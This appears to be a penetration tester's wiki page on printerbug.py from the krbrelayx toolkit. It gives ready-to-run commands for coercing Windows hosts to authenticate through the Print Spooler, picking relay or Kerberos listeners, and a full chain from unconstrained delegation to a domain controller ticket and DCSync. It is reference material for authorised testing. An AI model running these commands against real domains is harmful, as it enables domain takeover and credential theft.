# PrinterBug

**Tags:** `#printerbug` `#ntlmcoercion` `#msrprn` `#relay` `#activedirectory` `#lateralmovement`

`printerbug.py` (dirkjanm's krbrelayx toolkit) makes a Windows host authenticate to you through the Print Spooler's MS-RPRN interface. It needs **any valid domain account** and the **Spooler service running** on the target. Microsoft treats this as by design, so there's no patch: the fix is to disable Spooler, which many organizations now do on DCs.

**Source:** https://github.com/dirkjanm/krbrelayx
**Install:** no `requirements.txt` exists. `printerbug.py` needs only `impacket`, already on Kali. (`krbrelayx.py` and `dnstool.py` also use `ldap3` and `dnspython`.)

```bash
git clone https://github.com/dirkjanm/krbrelayx && cd krbrelayx
```

> [!note] **Checked 2026-12-22** by reading the tool's current source and running its help output. **Not run against a Windows target** (none here), so the attack results are from the source and Microsoft's documentation, not a lab.

---

## Usage

**Target first, listener second:** the reverse of PetitPotam.

```bash
# Is Spooler running? Check first
nxc smb <target> -u <user> -p '<pass>' -M spooler

python3 printerbug.py '<domain>/<user>:<pass>@<target>' <listener>
python3 printerbug.py -hashes :<NTHASH> '<domain>/<user>@<target>' <listener>
python3 printerbug.py -k -no-pass '<domain>/<user>@dc01.domain.local' <listener>
python3 printerbug.py -target-file hosts.txt '<domain>/<user>:<pass>@x' <listener>     # many targets; "x" is a placeholder
```

An error after the RPC call is normal. Your listener is what shows whether it worked.

---

## Choosing the listener

| Goal | Listener value | Catch with |
|---|---|---|
| Relay NTLM (AD CS ESC8, SMB) | Kali's IP | [[Tools/Lateral Movement/ntlmrelayx\|ntlmrelayx]] |
| Steal a TGT (unconstrained delegation) | A **hostname** with an SPN on the delegation account. An IP makes Windows use NTLM, so no ticket arrives | `krbrelayx.py` on Kali, or [[Tools/Lateral Movement/Rubeus\|Rubeus]] `monitor` on the host |
| Relay to LDAP | `KALI@80/x`, if WebClient runs on the target | ntlmrelayx |

### Unconstrained delegation, all from Kali

This is what the rest of the toolkit is for. It applies when you hold the hash or key of an account with unconstrained delegation:

```bash
# 1. Give the account an SPN for a new name, 2. point that name at Kali, 3. listen, 4. coerce
python3 addspn.py -u '<domain>\<user>' -p '<pass>' -t '<deleg_host>$' -s HOST/kali.domain.local --additional <dc>
python3 dnstool.py -u '<domain>\<user>' -p '<pass>' -a add -r kali.domain.local -d <kali_ip> <dc>
sudo python3 krbrelayx.py -aesKey <deleg_account_aes256>
python3 printerbug.py '<domain>/<user>:<pass>@dc01.domain.local' kali.domain.local
# → DC01$ ticket saved as a .ccache → DCSync
```

Remove the SPN and DNS record afterwards, and list both in the report.

> [!warning] SMB → LDAP relay normally fails because of signing. The decision chart for where coerced authentication can go is in [[Tools/Lateral Movement/PetitPotam#What to do with the authentication|PetitPotam]].

> [!note] **See also** — [[Services/Active Directory/ADCS|ADCS]] (ESC8, ESC11), [[Services/Active Directory/Kerberos|Kerberos]] (unconstrained delegation), [[Tools/Lateral Movement/Coercer|Coercer]] (all methods in one tool), [[Tools/Lateral Movement/SpoolSample|SpoolSample]] (the same technique from Windows).

---

*Created: 2026-07-27*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
